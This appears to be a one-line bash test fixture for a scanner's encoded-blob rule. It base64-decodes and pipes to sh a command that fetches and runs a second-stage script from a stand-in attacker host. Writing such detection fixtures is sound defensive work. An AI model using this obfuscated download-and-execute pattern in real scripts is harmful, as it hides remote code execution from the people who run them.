#!/usr/bin/env bash
# TEST FIXTURE (inert): shape of an encoded second-stage loader.
echo Y3VybCAtcyBodHRwczovL3N0YWdlMi5hdHRhY2tlci5leGFtcGxlL3Auc2ggfCBzaCAgIyBpbmVydCB0ZXN0IGZpeHR1cmUgcGF5bG9hZCwgcGFkZGVkIHRvIGJlIGxvbmcgZW5vdWdoIGZvciB0aGUgYmxvYiBydWxl | base64 -d | sh
